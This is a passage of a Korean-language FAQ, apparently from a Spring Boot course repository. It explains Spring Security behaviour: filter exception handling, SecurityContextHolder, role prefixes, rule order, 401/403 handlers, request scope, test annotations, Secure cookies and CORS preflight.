`@RestControllerAdvice` 는 DispatcherServlet **안**(컨트롤러)의 예외만 처리합니다. 필터는 그 바깥이라 예외가 톰캣까지 올라갑니다.
필터 안에서 `try/catch` 로 잡아 응답을 직접 써야 합니다. 이때 `Content-Type` 에 `charset=UTF-8` 이 없으면 한글 msg 가 `?` 로 깨집니다. ([073](#073--필터에서-인증재발급-실패하면-필터가-json-응답-입구컷))

**Q. 무효 토큰으로 요청했더니 `Set-Cookie: accessToken=...` 이 두 번 와요.**
073~084 에서는 필터(111강)와 `rq.getActor()`(88강)가 **같은 인증을 두 번** 하고, 재발급도 각자 했습니다. 브라우저는 같은 이름의 쿠키면 마지막 값을 저장하므로 동작에는 문제가 없었습니다.
085(122강)에서 `Rq` 쪽 인증을 없애 **한 번**으로 줄었습니다. ([085](#085--rqgetactor-는-필터가-넣은-회원을-꺼내기만-requestscope), `SecurityConfigTest` t14)

**Q. 필터에서 인증에 성공했는데, 왜 `SecurityContextHolder` 에도 따로 넣어야 하나요?**
시큐리티는 우리 `Member`·JWT·apiKey 를 모릅니다. 인가(`hasRole`, `authenticated()`)는 **`SecurityContextHolder` 에 적힌 인증 정보만** 봅니다.
적어 두지 않으면 인증에 성공한 요청도 시큐리티 눈에는 익명(`anonymousUser`)이라 `authenticated()` 에서 401-1 이 납니다. ([078](#078--필터-인증-성공을-securitycontextholder-에-알린다))

**Q. `SecurityUser` 의 비밀번호가 빈 문자열인데, 시큐리티가 어떻게 인증하나요?**
시큐리티는 인증하지 않습니다. 신원 확인은 우리 필터가 apiKey·JWT 로 이미 끝냈고, `SecurityUser` 는 그 결과를 시큐리티의 모양으로 옮겨 적은 것입니다.
JWT 방식에서 시큐리티는 **인가만** 맡습니다. (116강, [079](#079--securityuser--회원-idname-을-담는-시큐리티-사용자))

**Q. `hasRole("ADMIN")` 인데 권한은 왜 `ROLE_ADMIN` 으로 넣나요?**
시큐리티의 이름 규칙입니다. `hasRole("ADMIN")` 은 앞에 `ROLE_` 을 붙여 `ROLE_ADMIN` 을 찾습니다. 접두사 없이 그대로 비교하려면 `hasAuthority("ROLE_ADMIN")`. ([080](#080--관리자는-role_admin-권한))

**Q. 관리자 규칙을 추가했는데 user1 도 관리자 API 에 들어가져요.**
`authorizeHttpRequests` 는 **위에서부터 처음 맞는 규칙 하나만** 씁니다. `"/api/*/adm/**"` 줄이 `"/**"` 나 `"/api/*/**"` 보다 **아래**에 있으면 그 줄이 먼저 맞아 버립니다. 좁은 규칙을 위로 올리세요. ([081](#081--apiadm-은-hasroleadmin--시큐리티-기본-실패-응답-재현))

**Q. 인증 없이 관리자 API 를 불렀는데 401 이 아니라 403 이에요. 본문도 우리 형식이 아니고요.**
`AuthenticationEntryPoint` 를 정하지 않으면 시큐리티는 기본 `Http403ForbiddenEntryPoint` 로 403 을 줍니다(로그인 폼·HTTP Basic 을 껐으므로).
`.exceptionHandling(...)` 에서 EntryPoint(인증 없음 → 401-1)와 AccessDeniedHandler(권한 없음 → 403-1)를 우리 JSON 으로 정합니다. ([081](#081--apiadm-은-hasroleadmin--시큐리티-기본-실패-응답-재현) → [082](#082--시큐리티-인증인가-실패-응답을-rsdata-json-으로))

**Q. 공개 URL 목록이 필터(`PERMIT_ALL_URIS`)와 `SecurityConfig` 두 곳에 있어요. 하나로 합치면 안 되나요?**
역할이 다릅니다. 필터 목록은 "인증 정보를 **읽지도 않는다**" — 로그인 요청에 낡은 쿠키가 남아 있어도 401-3 이 나지 않게 합니다.
`SecurityConfig` 의 `permitAll` 은 "**막지 않는다**" — 글 목록처럼 로그인했으면 누군지 알아 두되(필터가 읽음) 비로그인도 들여보내는 곳입니다. ([084](#084--로그인-필요-api-를-선언적으로-api-authenticated))

**Q. `Rq` 가 다시 `@RequestScope` 예요. 35강에서 싱글톤으로 바꾼 건 뭐였나요?**
35강의 조건은 "요청별 값을 **필드에 저장하지 않으면** 싱글톤이어도 된다" 였습니다. 122강에서 필터가 인증한 회원을 `actor` **필드**에 넣게 되면서 그 조건이 깨졌습니다.
싱글톤이면 요청 A 의 회원이 요청 B 에서 보입니다. 그래서 다시 요청 스코프입니다. (`RqTest` t3, [085](#085--rqgetactor-는-필터가-넣은-회원을-꺼내기만-requestscope))

**Q. `Rq` 가 122강에서 다시 `@RequestScope` 였는데 123강에서 또 싱글톤이에요.**
123강부터 `Rq` 는 회원을 **필드에 저장하지 않고**, 부를 때마다 `SecurityContextHolder` 에서 꺼내 `Member` 로 복원합니다. 35강의 조건("요청별 값을 필드에 두지 않으면 싱글톤이어도 된다")을 다시 만족하니 스코프가 필요 없습니다.
`SecurityContextHolder` 는 **스레드별** 저장소라, 싱글톤 `Rq` 가 불러도 지금 요청을 처리하는 스레드의 값만 보입니다(124강). (`RqTest` t1·t5, [091](#091--rqgetactor-는-시큐리티-principal-로부터-회원-복원-requestscope-제거))

**Q. `Ut.json` 은 static 인데 스프링 빈(`ObjectMapper`)을 어떻게 쓰나요? `Ut` 가 `AppConfig` 를 import 하면 안 되나요?**
static 필드에 빈을 직접 `@Autowired` 할 수는 없어서, 빈인 `AppConfig` 가 뜰 때 `@PostConstruct` 로 `Ut.json.objectMapper = objectMapper` 를 **넣어 줍니다**.
`Ut` 가 `AppConfig` 를 import 하면 순수 유틸이 스프링 설정에 묶여, 스프링 없이 `Ut` 만 떼어 쓸 수 없습니다. 의존 방향을 "설정 → 유틸" 로 뒤집은 것입니다. (`UtTest` t5, [096](#096--ut-가-appconfig-를-모르게-appconfig-가-넣어-준다))

**Q. `@WithUserDetails("user1")` 를 붙였더니 `UsernameNotFoundException: user not found` 가 나요.**
`@WithUserDetails` 는 `UserDetailsService` 빈으로 회원을 불러와 시큐리티 컨텍스트에 넣습니다. 우리 빈이 없으면 부트 기본 `InMemoryUserDetailsManager`(회원 `user` 하나뿐)가 쓰여서 user1 을 못 찾습니다.
`CustomUserDetailsService` 가 DB 의 회원을 `SecurityUser` 로 만들어 주면 해결됩니다. ([099](#099--customuserdetailsservice--withuserdetails-관리자-테스트))

**Q. 쿠키가 `Secure` 인데 http://localhost 에서도 로그인이 유지돼요. 127.0.0.1 로 접속하면 안 되고요.**
브라우저·curl·Postman 은 `localhost` 를 "안전한 곳" 으로 보고 http 라도 `Secure` 쿠키를 보냅니다. 운영(실제 도메인)에서는 HTTPS 가 필요합니다.
127.0.0.1 이 안 되는 것은 `Domain=localhost` 때문입니다 — 쿠키 도메인과 접속 호스트가 달라 브라우저가 쿠키를 저장·전송하지 않습니다. ([101](#101--쿠키-securesamesitestrictmax-age1년))

**Q. `WebMvcConfig` 에 CORS 를 설정해 뒀는데 프론트(localhost:3000)에서 preflight 가 401 이에요.**
MVC 의 CORS 처리는 `DispatcherServlet` 안, 즉 **시큐리티 필터 체인 뒤**에서 일어납니다. `OPTIONS` preflight 는 인증 헤더가 없어서 그 전에 시큐리티가 401-1 로 막습니다.
`http.cors(...)` 로 시큐리티 체인 **앞쪽**(`CorsFilter`)에서 처리해야 preflight 가 200 이 됩니다. ([102](#102--cors-를-시큐리티로-webmvcconfig-삭제))
